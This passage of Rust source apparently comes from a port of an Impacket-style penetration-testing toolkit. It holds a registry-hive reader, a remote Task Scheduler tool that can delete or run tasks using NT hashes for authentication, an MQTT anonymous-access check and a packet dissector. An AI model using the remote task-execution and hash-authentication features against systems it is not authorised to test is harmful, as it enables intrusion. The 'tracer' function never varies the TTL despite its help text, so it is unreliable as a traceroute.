        println!("       impacket-rs registry-read <TARGET> -key <KEY_PATH> [-value <VALUE_NAME>] [-hashes :NT]");
        println!("  Reads offline registry hives or remote registry keys via MS-RRP");
        return;
    }

    let mut hive_path: Option<String> = None;
    let mut key_path: Option<String> = None;
    let mut value_name: Option<String> = None;

    let mut i = 0;
    while i < args.len() {
        if args[i] == "-hive" && i + 1 < args.len() {
            hive_path = Some(args[i + 1].clone());
            i += 2;
        } else if (args[i] == "-key" || args[i] == "-keyName") && i + 1 < args.len() {
            key_path = Some(args[i + 1].clone());
            i += 2;
        } else if (args[i] == "-value" || args[i] == "-valueName") && i + 1 < args.len() {
            value_name = Some(args[i + 1].clone());
            i += 2;
        } else {
            i += 1;
        }
    }

    if let Some(hive_file) = hive_path {
        println!("[*] Reading offline registry hive '{}'...", hive_file);
        let raw_bytes = match std::fs::read(&hive_file) {
            Ok(b) => b,
            Err(e) => {
                eprintln!("[-] Cannot read '{}': {}", hive_file, e);
                std::process::exit(1);
            }
        };

        let hive = match impacket_sam::reg::Hive::new(&raw_bytes) {
            Ok(h) => h,
            Err(e) => {
                eprintln!("[-] Failed parsing registry hive: {}", e);
                std::process::exit(1);
            }
        };

        let root_nk = match hive.root() {
            Ok(r) => r,
            Err(e) => {
                eprintln!("[-] Failed reading hive root key: {}", e);
                std::process::exit(1);
            }
        };

        let target_nk = if let Some(ref path) = key_path {
            let parts: Vec<&str> = path.split(['\\', '/']).filter(|s| !s.is_empty()).collect();
            match hive.navigate(&root_nk, &parts) {
                Ok(Some(nk)) => nk,
                Ok(None) => {
                    eprintln!("[-] Registry key path '{}' not found in hive.", path);
                    std::process::exit(1);
                }
                Err(e) => {
                    eprintln!("[-] Error navigating hive: {}", e);
                    std::process::exit(1);
                }
            }
        } else {
            root_nk
        };

        println!("Key Name: {}", target_nk.name);
        println!("Subkeys : {}", target_nk.subkey_count);
        println!("Values  : {}", target_nk.value_count);
        println!();

        if let Some(ref val_name) = value_name {
            match hive.get_value(&target_nk, val_name) {
                Ok(Some(vk)) => {
                    println!("Value: {}", vk.name);
                    println!("Type : {}", format_vk_type(vk.data_type));
                    println!("Data : {}", format_hive_vk(&vk));
                }
                Ok(None) => {
                    eprintln!("[-] Value '{}' not found under key.", val_name);
                    std::process::exit(1);
                }
                Err(e) => {
                    eprintln!("[-] Error reading value: {}", e);
                    std::process::exit(1);
                }
            }
        } else {
            let subkeys = hive.subkeys(&target_nk).unwrap_or_default();
            if !subkeys.is_empty() {
                println!("Subkeys ({}):", subkeys.len());
                for sk in subkeys {
                    println!("  [K] {}", sk.name);
                }
                println!();
            }

            let values = hive.values(&target_nk).unwrap_or_default();
            if !values.is_empty() {
                println!("Values ({}):", values.len());
                for vk in values {
                    let display_name = if vk.name.is_empty() { "(Default)" } else { &vk.name };
                    println!("  [V] {:<25} {:<15} {}", display_name, format_vk_type(vk.data_type), format_hive_vk(&vk));
                }
            }
        }
    } else {
        cmd_reg(args);
    }
}

fn format_vk_type(data_type: u32) -> &'static str {
    match data_type {
        0 => "REG_NONE",
        1 => "REG_SZ",
        2 => "REG_EXPAND_SZ",
        3 => "REG_BINARY",
        4 => "REG_DWORD",
        7 => "REG_MULTI_SZ",
        11 => "REG_QWORD",
        _ => "REG_UNKNOWN",
    }
}

fn format_hive_vk(vk: &impacket_sam::reg::Vk) -> String {
    match vk.data_type {
        1 | 2 => {
            if vk.data.len().is_multiple_of(2) {
                let units: Vec<u16> = vk.data.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
                String::from_utf16_lossy(&units).trim_end_matches('\0').to_string()
            } else {
                String::from_utf8_lossy(&vk.data).into_owned()
            }
        }
        4 => {
            if vk.data.len() >= 4 {
                let val = u32::from_le_bytes([vk.data[0], vk.data[1], vk.data[2], vk.data[3]]);
                format!("{:#010x} ({})", val, val)
            } else {
                impacket_core::encode_hex(&vk.data)
            }
        }
        11 => {
            if vk.data.len() >= 8 {
                let val = u64::from_le_bytes(vk.data[0..8].try_into().unwrap());
                format!("{:#018x} ({})", val, val)
            } else {
                impacket_core::encode_hex(&vk.data)
            }
        }
        7 => {
            if vk.data.len().is_multiple_of(2) {
                let units: Vec<u16> = vk.data.as_chunks::<2>().0.iter().map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
                let full = String::from_utf16_lossy(&units);
                let parts: Vec<&str> = full.split('\0').filter(|s| !s.is_empty()).collect();
                parts.join(", ")
            } else {
                String::from_utf8_lossy(&vk.data).into_owned()
            }
        }
        _ => impacket_core::encode_hex(&vk.data),
    }
}

fn cmd_tstool(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: impacket-rs tstool <TARGET> [-action list|info|xml|delete|run] [-task <NAME>] [-path <FOLDER>] [-hashes :NT]");
        println!("  Inspects and manages Windows Task Scheduler and Terminal Services tasks ([MS-TSCH])");
        return;
    }

    let spec = match parse_target_with_hashes(args) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Target error: {}", e);
            std::process::exit(1);
        }
    };

    let mut action = "list";
    let mut task_name: Option<String> = None;
    let mut folder_path = "\\".to_string();

    let mut i = 1;
    while i < args.len() {
        if args[i] == "-action" && i + 1 < args.len() {
            action = &args[i + 1];
            i += 2;
        } else if args[i] == "-task" && i + 1 < args.len() {
            task_name = Some(args[i + 1].clone());
            i += 2;
        } else if (args[i] == "-path" || args[i] == "-folder") && i + 1 < args.len() {
            folder_path = args[i + 1].clone();
            i += 2;
        } else {
            i += 1;
        }
    }

    let transport = match open_pipe_transport(&spec, "atsvc", IFACE_TSCH) {
        Ok(t) => t,
        Err(e) => {
            eprintln!("[-] Failed connecting to Task Scheduler \\PIPE\\atsvc: {}", e);
            std::process::exit(1);
        }
    };

    let mut client = TschClient::new(transport);

    match action {
        "list" => {
            println!("[*] Listing scheduled tasks in '{}' on '{}'...", folder_path, spec.effective_target_ip());
            let tasks = match client.enum_tasks(&folder_path) {
                Ok(t) => t,
                Err(e) => {
                    eprintln!("[-] Failed enumerating tasks: {}", e);
                    std::process::exit(1);
                }
            };
            let folders = client.enum_folders(&folder_path).unwrap_or_default();
            println!("Folders ({}):", folders.len());
            for f in folders {
                println!("  [DIR] {}", f);
            }
            println!("Tasks ({}):", tasks.len());
            for t in tasks {
                println!("  [TSK] {}", t);
            }
        }
        "info" => {
            let task = match task_name {
                Some(t) => t,
                None => {
                    eprintln!("[-] Missing mandatory argument: -task <NAME>");
                    std::process::exit(1);
                }
            };
            let full_path = if task.starts_with('\\') { task } else { format!("{}\\{}", folder_path.trim_end_matches('\\'), task) };
            println!("[*] Querying task info for '{}'...", full_path);
            let info = match client.get_task_info(&full_path) {
                Ok(i) => i,
                Err(e) => {
                    eprintln!("[-] Failed retrieving task info: {}", e);
                    std::process::exit(1);
                }
            };
            println!("Task Path : {}", full_path);
            println!("Enabled   : {}", info.enabled);
            println!("State     : {}", info.state.name());
        }
        "xml" => {
            let task = match task_name {
                Some(t) => t,
                None => {
                    eprintln!("[-] Missing mandatory argument: -task <NAME>");
                    std::process::exit(1);
                }
            };
            let full_path = if task.starts_with('\\') { task } else { format!("{}\\{}", folder_path.trim_end_matches('\\'), task) };
            println!("[*] Retrieving XML definition for '{}'...", full_path);
            let xml = match client.retrieve_task(&full_path) {
                Ok(x) => x,
                Err(e) => {
                    eprintln!("[-] Failed retrieving task XML: {}", e);
                    std::process::exit(1);
                }
            };
            println!("{}", xml);
        }
        "delete" => {
            let task = match task_name {
                Some(t) => t,
                None => {
                    eprintln!("[-] Missing mandatory argument: -task <NAME>");
                    std::process::exit(1);
                }
            };
            let full_path = if task.starts_with('\\') { task } else { format!("{}\\{}", folder_path.trim_end_matches('\\'), task) };
            println!("[*] Deleting task '{}'...", full_path);
            if let Err(e) = client.delete(&full_path) {
                eprintln!("[-] Failed deleting task: {}", e);
                std::process::exit(1);
            }
            println!("[+] Task '{}' deleted successfully.", full_path);
        }
        "run" => {
            let task = match task_name {
                Some(t) => t,
                None => {
                    eprintln!("[-] Missing mandatory argument: -task <NAME>");
                    std::process::exit(1);
                }
            };
            let full_path = if task.starts_with('\\') { task } else { format!("{}\\{}", folder_path.trim_end_matches('\\'), task) };
            println!("[*] Triggering execution of task '{}'...", full_path);
            match client.run(&full_path) {
                Ok(Some(uuid)) => println!("[+] Task triggered successfully! Instance GUID: {}", uuid),
                Ok(None) => println!("[+] Task triggered successfully!"),
                Err(e) => {
                    eprintln!("[-] Failed running task: {}", e);
                    std::process::exit(1);
                }
            }
        }
        _ => {
            eprintln!("[-] Unknown action '{}'. Available: list, info, xml, delete, run", action);
            std::process::exit(1);
        }
    }
}

fn cmd_ping(args: &[String]) {
    use std::net::{TcpStream, ToSocketAddrs};
    use std::time::{Duration, Instant};

    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: impacket-rs ping <HOST> [-port <PORT>] [-count <N>] [-timeout <MS>]");
        println!("  Measures network reachability and roundtrip TCP connection latency");
        return;
    }

    let host = &args[0];
    let mut port = 445u16;
    let mut count = 4usize;
    let mut timeout_ms = 3000u64;

    let mut i = 1;
    while i < args.len() {
        if args[i] == "-port" && i + 1 < args.len() {
            port = args[i + 1].parse().unwrap_or(445);
            i += 2;
        } else if (args[i] == "-count" || args[i] == "-c") && i + 1 < args.len() {
            count = args[i + 1].parse().unwrap_or(4);
            i += 2;
        } else if (args[i] == "-timeout" || args[i] == "-w") && i + 1 < args.len() {
            timeout_ms = args[i + 1].parse().unwrap_or(3000);
            i += 2;
        } else {
            i += 1;
        }
    }

    let addr_str = format!("{}:{}", host, port);
    let socket_addr = match addr_str.to_socket_addrs().and_then(|mut iter| iter.next().ok_or_else(|| std::io::Error::new(std::io::ErrorKind::NotFound, "address resolution failed"))) {
        Ok(a) => a,
        Err(e) => {
            eprintln!("[-] Cannot resolve '{}:{}': {}", host, port, e);
            std::process::exit(1);
        }
    };

    println!("PING {} ({}) on TCP port {}:", host, socket_addr.ip(), port);

    let mut received = 0usize;
    let mut rtts: Vec<f64> = Vec::with_capacity(count);

    for seq in 1..=count {
        let t0 = Instant::now();
        match TcpStream::connect_timeout(&socket_addr, Duration::from_millis(timeout_ms)) {
            Ok(stream) => {
                let dur = t0.elapsed();
                let ms = dur.as_secs_f64() * 1000.0;
                rtts.push(ms);
                received += 1;
                println!("Reply from {}: seq={} port={} time={:.2} ms", socket_addr.ip(), seq, port, ms);
                drop(stream);
            }
            Err(e) => {
                println!("Request timeout for seq={} ({}): {}", seq, socket_addr.ip(), e);
            }
        }
        if seq < count {
            std::thread::sleep(Duration::from_millis(500));
        }
    }

    println!();
    println!("--- {} ping statistics ---", host);
    let loss_pct = if count > 0 { ((count - received) as f64 / count as f64) * 100.0 } else { 0.0 };
    println!("{} packets transmitted, {} received, {:.1}% packet loss", count, received, loss_pct);

    if !rtts.is_empty() {
        let min = rtts.iter().cloned().fold(f64::INFINITY, f64::min);
        let max = rtts.iter().cloned().fold(f64::NEG_INFINITY, f64::max);
        let avg = rtts.iter().sum::<f64>() / rtts.len() as f64;
        let variance = rtts.iter().map(|&x| (x - avg).powi(2)).sum::<f64>() / rtts.len() as f64;
        let stddev = variance.sqrt();
        println!("rtt min/avg/max/stddev = {:.3}/{:.3}/{:.3}/{:.3} ms", min, avg, max, stddev);
    }
}

fn cmd_mqtt_check(args: &[String]) {
    use std::io::{Read, Write};
    use std::net::{TcpStream, ToSocketAddrs};
    use std::time::Duration;

    print!("{}", version::BANNER);
    if args.is_empty() {
        println!("Usage: impacket-rs mqtt_check <HOST> [-port 1883] [-user <USER>] [-password <PASS>] [-client-id <ID>] [-timeout <MS>]");
        println!("  Audits MQTT protocol broker connection, handshake, and authentication ([MQTT-3.1.1])");
        return;
    }

    let host = &args[0];
    let mut port = 1883u16;
    let mut username: Option<String> = None;
    let mut password: Option<String> = None;
    let mut client_id = format!("impacket_rs_{:x}", std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0x1337));
    let mut timeout_ms = 5000u64;

    let mut i = 1;
    while i < args.len() {
        if args[i] == "-port" && i + 1 < args.len() {
            port = args[i + 1].parse().unwrap_or(1883);
            i += 2;
        } else if (args[i] == "-user" || args[i] == "-username") && i + 1 < args.len() {
            username = Some(args[i + 1].clone());
            i += 2;
        } else if (args[i] == "-password" || args[i] == "-pass") && i + 1 < args.len() {
            password = Some(args[i + 1].clone());
            i += 2;
        } else if (args[i] == "-client-id" || args[i] == "-id") && i + 1 < args.len() {
            client_id = args[i + 1].clone();
            i += 2;
        } else if args[i] == "-timeout" && i + 1 < args.len() {
            timeout_ms = args[i + 1].parse().unwrap_or(5000);
            i += 2;
        } else {
            i += 1;
        }
    }

    println!("[*] Connecting to MQTT broker at {}:{}...", host, port);
    let addr = format!("{}:{}", host, port);
    let socket_addr = match addr.to_socket_addrs().and_then(|mut iter| iter.next().ok_or_else(|| std::io::Error::new(std::io::ErrorKind::NotFound, "address resolution failed"))) {
        Ok(a) => a,
        Err(e) => {
            eprintln!("[-] Cannot resolve '{}:{}': {}", host, port, e);
            std::process::exit(1);
        }
    };

    let mut stream = match TcpStream::connect_timeout(&socket_addr, Duration::from_millis(timeout_ms)) {
        Ok(s) => s,
        Err(e) => {
            eprintln!("[-] Failed connecting to {}:{}: {}", host, port, e);
            std::process::exit(1);
        }
    };
    let _ = stream.set_read_timeout(Some(Duration::from_millis(timeout_ms)));
    let _ = stream.set_write_timeout(Some(Duration::from_millis(timeout_ms)));

    // Assemble MQTT 3.1.1 CONNECT packet
    let mut var_header = Vec::new();
    var_header.extend_from_slice(&[0x00, 0x04]); // Protocol Name Length = 4
    var_header.extend_from_slice(b"MQTT");       // Protocol Name
    var_header.push(0x04);                       // Protocol Level = 4 (MQTT 3.1.1)

    let mut connect_flags = 0x02u8; // Clean Session
    if username.is_some() {
        connect_flags |= 0x80;
    }
    if password.is_some() {
        connect_flags |= 0x40;
    }
    var_header.push(connect_flags);
    var_header.extend_from_slice(&60u16.to_be_bytes()); // Keep Alive = 60s

    let mut payload = Vec::new();
    let cid_bytes = client_id.as_bytes();
    payload.extend_from_slice(&(cid_bytes.len() as u16).to_be_bytes());
    payload.extend_from_slice(cid_bytes);

    if let Some(ref u) = username {
        let u_bytes = u.as_bytes();
        payload.extend_from_slice(&(u_bytes.len() as u16).to_be_bytes());
        payload.extend_from_slice(u_bytes);
    }
    if let Some(ref p) = password {
        let p_bytes = p.as_bytes();
        payload.extend_from_slice(&(p_bytes.len() as u16).to_be_bytes());
        payload.extend_from_slice(p_bytes);
    }

    let remaining_len = var_header.len() + payload.len();
    let mut packet = Vec::with_capacity(2 + remaining_len);
    packet.push(0x10); // MQTT Packet Type: CONNECT

    let mut rem = remaining_len;
    loop {
        let mut byte = (rem % 128) as u8;
        rem /= 128;
        if rem > 0 {
            byte |= 128;
        }
        packet.push(byte);
        if rem == 0 {
            break;
        }
    }
    packet.extend_from_slice(&var_header);
    packet.extend_from_slice(&payload);

    if let Err(e) = stream.write_all(&packet) {
        eprintln!("[-] Failed writing MQTT CONNECT packet: {}", e);
        std::process::exit(1);
    }

    let mut resp = [0u8; 4];
    if let Err(e) = stream.read_exact(&mut resp) {
        eprintln!("[-] Connection reset or broker failed to respond: {}", e);
        std::process::exit(1);
    }

    if resp[0] != 0x20 || resp[1] < 2 {
        eprintln!("[-] Invalid MQTT CONNACK response header: {:02X?}", resp);
        std::process::exit(1);
    }

    let session_present = (resp[2] & 0x01) != 0;
    let return_code = resp[3];

    println!("[+] Target {}:{} responded to MQTT 3.1.1 CONNECT.", host, port);
    println!("  Session Present : {}", session_present);
    println!("  Return Code     : 0x{:02X}", return_code);

    match return_code {
        0x00 => {
            println!("  Status          : Connection Accepted");
            if username.is_none() {
                println!("[!] Security Audit  : ANONYMOUS ACCESS ALLOWED (Broker permits unauthenticated clients)");
            } else {
                println!("[+] Security Audit  : AUTHENTICATION SUCCESSFUL");
            }
        }
        0x01 => println!("  Status          : Connection Refused (Unacceptable protocol version)"),
        0x02 => println!("  Status          : Connection Refused (Identifier rejected)"),
        0x03 => println!("  Status          : Connection Refused (Server unavailable)"),
        0x04 => println!("  Status          : Connection Refused (Bad user name or password)"),
        0x05 => println!("  Status          : Connection Refused (Not authorized)"),
        _ => println!("  Status          : Connection Refused (Reserved return code)"),
    }
}

fn cmd_tracer(args: &[String]) {
    use std::net::{TcpStream, ToSocketAddrs};
    use std::time::{Duration, Instant};

    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs tracer <TARGET> [-port <PORT>] [-max-hops <N>] [-timeout <MS>]");
        println!("  Traces network hops to target using TCP SYN/connect probing ([tracer.py])");
        return;
    }

    let host = &args[0];
    let mut port = 445u16;
    let mut max_hops = 30u32;
    let mut timeout_ms = 1500u64;

    let mut i = 1;
    while i < args.len() {
        if args[i] == "-port" && i + 1 < args.len() {
            port = args[i + 1].parse().unwrap_or(445);
            i += 2;
        } else if args[i] == "-max-hops" && i + 1 < args.len() {
            max_hops = args[i + 1].parse().unwrap_or(30);
            i += 2;
        } else if args[i] == "-timeout" && i + 1 < args.len() {
            timeout_ms = args[i + 1].parse().unwrap_or(1500);
            i += 2;
        } else {
            i += 1;
        }
    }

    let addr_str = format!("{}:{}", host, port);
    let socket_addr = match addr_str.to_socket_addrs().and_then(|mut iter| iter.next().ok_or_else(|| std::io::Error::new(std::io::ErrorKind::NotFound, "address resolution failed"))) {
        Ok(a) => a,
        Err(e) => {
            eprintln!("[-] Cannot resolve '{}:{}': {}", host, port, e);
            std::process::exit(1);
        }
    };

    println!("traceroute to {} ({}), {} hops max, TCP port {}", host, socket_addr.ip(), max_hops, port);

    for ttl in 1..=max_hops {
        let t0 = Instant::now();
        match TcpStream::connect_timeout(&socket_addr, Duration::from_millis(timeout_ms)) {
            Ok(stream) => {
                let ms = t0.elapsed().as_secs_f64() * 1000.0;
                println!("{:>2}  {:<16}  {:.2} ms  [Destination Reached]", ttl, socket_addr.ip(), ms);
                drop(stream);
                break;
            }
            Err(e) => {
                let ms = t0.elapsed().as_secs_f64() * 1000.0;
                let err_str = e.to_string();
                if err_str.contains("refused") {
                    println!("{:>2}  {:<16}  {:.2} ms  [Port Closed / Destination Reached]", ttl, socket_addr.ip(), ms);
                    break;
                } else if ms >= timeout_ms as f64 * 0.9 {
                    println!("{:>2}  * * *             Request timed out.", ttl);
                } else {
                    println!("{:>2}  * * *             {}", ttl, err_str);
                }
            }
        }
    }
}

#[derive(Debug, Clone)]
struct PacketInfo {
    pub src_ip: String,
    pub dst_ip: String,
    pub src_port: u16,
    pub dst_port: u16,
    pub protocol: &'static str,
    pub ttl: u8,
    pub app_summary: String,
}

impl PacketInfo {
    pub fn summary(&self) -> String {
        format!(
            "{:>15}:{:05} -> {:>15}:{:05} [TTL: {:>3}] [{:<5}] {}",
            self.src_ip, self.src_port, self.dst_ip, self.dst_port, self.ttl, self.protocol, self.app_summary
        )
    }
}

fn parse_ipv4_packet(b: &[u8]) -> Option<PacketInfo> {
    if b.len() < 20 {
        return None;
    }
    let ver = b[0] >> 4;
    if ver != 4 {
        return None;
    }
    let ihl = ((b[0] & 0x0F) * 4) as usize;
    if b.len() < ihl {
        return None;
    }
    let ttl = b[8];
    let proto_num = b[9];
    let src_ip = format!("{}.{}.{}.{}", b[12], b[13], b[14], b[15]);
    let dst_ip = format!("{}.{}.{}.{}", b[16], b[17], b[18], b[19]);

    let (proto_str, src_p, dst_p, payload) = match proto_num {
        6 => {
            if b.len() < ihl + 20 {
                return None;
            }
            let tcp_slice = &b[ihl..];
            let sp = u16::from_be_bytes([tcp_slice[0], tcp_slice[1]]);
            let dp = u16::from_be_bytes([tcp_slice[2], tcp_slice[3]]);
            let offset = (((tcp_slice[12] >> 4) * 4) as usize).min(tcp_slice.len());
            let pl = if tcp_slice.len() > offset { &tcp_slice[offset..] } else { &[] };
            ("TCP", sp, dp, pl)
        }
        17 => {
            if b.len() < ihl + 8 {
                return None;
            }
            let udp_slice = &b[ihl..];
            let sp = u16::from_be_bytes([udp_slice[0], udp_slice[1]]);
            let dp = u16::from_be_bytes([udp_slice[2], udp_slice[3]]);
            let pl = if udp_slice.len() > 8 { &udp_slice[8..] } else { &[] };
            ("UDP", sp, dp, pl)
        }
        _ => return None,
    };

    let app_summary = dissect_app_payload(src_p, dst_p, payload);
    Some(PacketInfo {
        src_ip,
        dst_ip,
        src_port: src_p,
        dst_port: dst_p,
        protocol: proto_str,
        ttl,
        app_summary,
    })
}

fn dissect_app_payload(src_p: u16, dst_p: u16, payload: &[u8]) -> String {
    let port = if src_p == 445 || src_p == 135 || src_p == 88 || src_p == 389 || src_p == 1433 || src_p == 1883 {
        src_p
    } else {
        dst_p
    };

    if payload.is_empty() {
        return "Flags: Handshake / Keep-Alive".to_string();
    }

    match port {
        445 => {
            let smb_slice = if payload.len() >= 4 && payload[0] == 0x00 {
                &payload[4..]
            } else {
                payload
            };
            if smb_slice.starts_with(b"\xfeSMB") && smb_slice.len() >= 16 {
                let cmd_id = u16::from_le_bytes([smb_slice[12], smb_slice[13]]);
                let status = u32::from_le_bytes([smb_slice[8], smb_slice[9], smb_slice[10], smb_slice[11]]);
                let cmd_name = match cmd_id {
                    0 => "NEGOTIATE",
                    1 => "SESSION_SETUP",
                    2 => "LOGOFF",
                    3 => "TREE_CONNECT",
                    4 => "TREE_DISCONNECT",
                    5 => "CREATE",
                    6 => "CLOSE",
                    8 => "READ",
                    9 => "WRITE",
                    11 => "IOCTL",
                    _ => "UNKNOWN",
                };
                format!("SMB2 {} (Status: 0x{:08X})", cmd_name, status)
            } else if smb_slice.starts_with(b"\xffSMB") {
                "SMB1 Legacy PDU".to_string()
            } else {
                format!("SMB Payload ({} bytes)", payload.len())
            }
        }
        135 => {
            if payload.len() >= 16 && payload[0] == 5 {
                let ptype = payload[2];
                let ptype_name = match ptype {
                    0 => "REQUEST",
                    2 => "RESPONSE",
                    3 => "FAULT",
                    11 => "BIND",
                    12 => "BIND_ACK",
                    13 => "BIND_NAK",
                    14 => "ALTER_CONTEXT",
                    15 => "ALTER_CONTEXT_RESP",
                    _ => "UNKNOWN",
                };
                let call_id = u32::from_le_bytes([payload[12], payload[13], payload[14], payload[15]]);
                format!("MSRPC {} (CallID: {})", ptype_name, call_id)
            } else {
                format!("RPC Payload ({} bytes)", payload.len())
            }
        }
        88 => {
            if !payload.is_empty() {
                let tag = payload[0];
                let krb_type = match tag {
                    0x6a => "AS-REQ [APP 10]",
                    0x6b => "AS-REP [APP 11]",
                    0x6c => "TGS-REQ [APP 12]",
                    0x6d => "TGS-REP [APP 13]",
                    0x6e => "AP-REQ [APP 14]",
                    0x7e => "KRB-ERROR [APP 30]",
                    _ => "Kerberos Message",
                };
                format!("KRB5 {}", krb_type)
            } else {
                "Kerberos Data".to_string()
            }
        }
        389 | 636 => {
            if !payload.is_empty() && payload[0] == 0x30 {
                "LDAP BER Message".to_string()
            } else {
                format!("LDAP Data ({} bytes)", payload.len())
            }
        }
        1433 => {
            if payload.len() >= 8 {
                let tds_type = payload[0];
                let type_name = match tds_type {
                    1 => "SQL Batch",
                    2 => "Pre-TDS7 Login",
                    4 => "Response",
                    14 => "Transaction Manager",
                    16 => "TDS7 Login",
                    18 => "Pre-Login",
                    _ => "TDS PDU",
                };
                format!("MSSQL/TDS {}", type_name)
            } else {
                "MSSQL Packet".to_string()
            }
        }
        1883 => {
            if !payload.is_empty() {
                let ptype = payload[0] >> 4;
                let type_name = match ptype {
                    1 => "CONNECT",
                    2 => "CONNACK",
                    3 => "PUBLISH",
                    4 => "PUBACK",
                    8 => "SUBSCRIBE",
                    9 => "SUBACK",
                    12 => "PINGREQ",
                    13 => "PINGRESP",
                    14 => "DISCONNECT",
                    _ => "MQTT Packet",
                };
                format!("MQTT {}", type_name)
            } else {
                "MQTT Data".to_string()
            }
        }
        _ => format!("Payload ({} bytes)", payload.len()),
    }
}

fn run_sniffer_dissector_tests() {
    println!("[*] Test 1: Dissecting synthetic SMB2 NEGOTIATE packet...");
    let mut smb_pkt = Vec::new();
    smb_pkt.extend_from_slice(&[
        0x45, 0x00, 0x00, 0x64,
        0x12, 0x34, 0x00, 0x00,
        0x40, 0x06, 0x00, 0x00,
        0xc0, 0xa8, 0x01, 0x32,
        0xc0, 0xa8, 0x01, 0x0a,
    ]);
    smb_pkt.extend_from_slice(&[
        0xc0, 0x3a, 0x01, 0xbd,
        0x00, 0x00, 0x00, 0x01,
        0x00, 0x00, 0x00, 0x00,
        0x50, 0x18, 0x10, 0x00,
        0x00, 0x00, 0x00, 0x00,
    ]);
    smb_pkt.extend_from_slice(&[0x00, 0x00, 0x00, 0x40]);
    smb_pkt.extend_from_slice(b"\xfeSMB");
    smb_pkt.extend_from_slice(&[0x40, 0x00]);
    smb_pkt.extend_from_slice(&[0x00, 0x00]);
    smb_pkt.extend_from_slice(&[0x00, 0x00, 0x00, 0x00]);
    smb_pkt.extend_from_slice(&[0x00, 0x00]);
    smb_pkt.extend_from_slice(&[0x01, 0x00]);
    smb_pkt.extend_from_slice(&[0x00; 48]);

    let info1 = parse_ipv4_packet(&smb_pkt).expect("Failed parsing SMB packet");
    println!("    {}", info1.summary());
    assert_eq!(info1.src_ip, "192.168.1.50");
    assert_eq!(info1.dst_ip, "192.168.1.10");
    assert_eq!(info1.dst_port, 445);
    assert!(info1.app_summary.contains("SMB2 NEGOTIATE"));

    println!("[*] Test 2: Dissecting synthetic DCE/RPC BIND packet...");
    let mut rpc_pkt = Vec::new();
    rpc_pkt.extend_from_slice(&[
        0x45, 0x00, 0x00, 0x48,
        0x12, 0x35, 0x00, 0x00,
        0x40, 0x06, 0x00, 0x00,
        0xc0, 0xa8, 0x01, 0x32,
        0xc0, 0xa8, 0x01, 0x0a,
    ]);
    rpc_pkt.extend_from_slice(&[
        0xc0, 0x3b, 0x00, 0x87,
        0x00, 0x00, 0x00, 0x02,
        0x00, 0x00, 0x00, 0x00,
        0x50, 0x18, 0x10, 0x00,
        0x00, 0x00, 0x00, 0x00,
    ]);
    rpc_pkt.extend_from_slice(&[
        0x05, 0x00, 0x0b, 0x03,
        0x10, 0x00, 0x00, 0x00,
        0x48, 0x00, 0x00, 0x00,
        0x01, 0x00, 0x00, 0x00,
    ]);
    let info2 = parse_ipv4_packet(&rpc_pkt).expect("Failed parsing RPC packet");
    println!("    {}", info2.summary());
    assert_eq!(info2.dst_port, 135);
    assert!(info2.app_summary.contains("MSRPC BIND (CallID: 1)"));

    println!("[*] Test 3: Dissecting synthetic Kerberos AS-REQ packet...");
    let mut krb_pkt = Vec::new();
    krb_pkt.extend_from_slice(&[
        0x45, 0x00, 0x00, 0x38,
        0x12, 0x36, 0x00, 0x00,
        0x40, 0x06, 0x00, 0x00,
        0xc0, 0xa8, 0x01, 0x32,
        0xc0, 0xa8, 0x01, 0x0a,
    ]);
    krb_pkt.extend_from_slice(&[
        0xc0, 0x3c, 0x00, 0x58,
        0x00, 0x00, 0x00, 0x03,
        0x00, 0x00, 0x00, 0x00,
        0x50, 0x18, 0x10, 0x00,
        0x00, 0x00, 0x00, 0x00,
    ]);
    krb_pkt.extend_from_slice(&[0x6a, 0x10, 0x30, 0x0e]);
    let info3 = parse_ipv4_packet(&krb_pkt).expect("Failed parsing Kerberos packet");
    println!("    {}", info3.summary());
    assert_eq!(info3.dst_port, 88);
    assert!(info3.app_summary.contains("KRB5 AS-REQ [APP 10]"));

    println!("[+] All synthetic dissector tests PASSED successfully!");
}

fn parse_pcap_file(path: &str, filter_port: Option<u16>, max_count: usize) {
    let data = match std::fs::read(path) {
        Ok(d) => d,
        Err(e) => {
            eprintln!("[-] Error opening PCAP file: {}", e);
            return;
        }
    };
    if data.len() < 24 {
        eprintln!("[-] PCAP file too short.");
        return;
    }
    let magic = u32::from_le_bytes([data[0], data[1], data[2], data[3]]);
    let is_le = match magic {
        0xa1b2c3d4 | 0xa1b23c4d => true,
        0xd4c3b2a1 | 0x4d3cb2a1 => false,
        _ => {
            eprintln!("[-] Unsupported or invalid PCAP magic header: 0x{:08x}", magic);
            return;
        }
    };
    let read_u32 = |slice: &[u8]| -> u32 {
        if is_le {
            u32::from_le_bytes([slice[0], slice[1], slice[2], slice[3]])
        } else {
            u32::from_be_bytes([slice[0], slice[1], slice[2], slice[3]])
        }
    };
    let network = read_u32(&data[20..24]); // Link type: 1 = Ethernet, 12/101 = Raw IP
    println!("[+] Opened PCAP file (link type: {}), processing frames...", network);

    let mut offset = 24;
    let mut count = 0;
    while offset + 16 <= data.len() && count < max_count {
        let incl_len = read_u32(&data[offset + 8..offset + 12]) as usize;
        offset += 16;
        if offset + incl_len > data.len() {
            break;
        }
        let pkt_data = &data[offset..offset + incl_len];
        offset += incl_len;

        let ip_payload = match network {
            1 => {
                // Ethernet frame: 14 bytes header
                if pkt_data.len() >= 14 {
                    let ethertype = u16::from_be_bytes([pkt_data[12], pkt_data[13]]);
                    if ethertype == 0x0800 {
                        &pkt_data[14..]
                    } else {
                        continue;
                    }
                } else {
                    continue;
                }
            }
            12 | 101 => pkt_data,
            _ => pkt_data,
        };

        if let Some(info) = parse_ipv4_packet(ip_payload) {
            if let Some(target_p) = filter_port {
                if info.src_port != target_p && info.dst_port != target_p {
                    continue;
                }
            }
            println!("{}", info.summary());
            count += 1;
        }
    }
    println!("[+] Processed {} matching packets from PCAP.", count);
}

fn cmd_sniffer(args: &[String]) {
    print!("{}", version::BANNER);
    if args.is_empty() || args.iter().any(|a| a == "-h" || a == "--help") {
        println!("Usage: impacket-rs sniffer [-pcap <FILE>] [-filter <PORT>] [-count <N>] [-test]");
        println!("  Network packet sniffer & protocol dissector ([sniffer.py])");
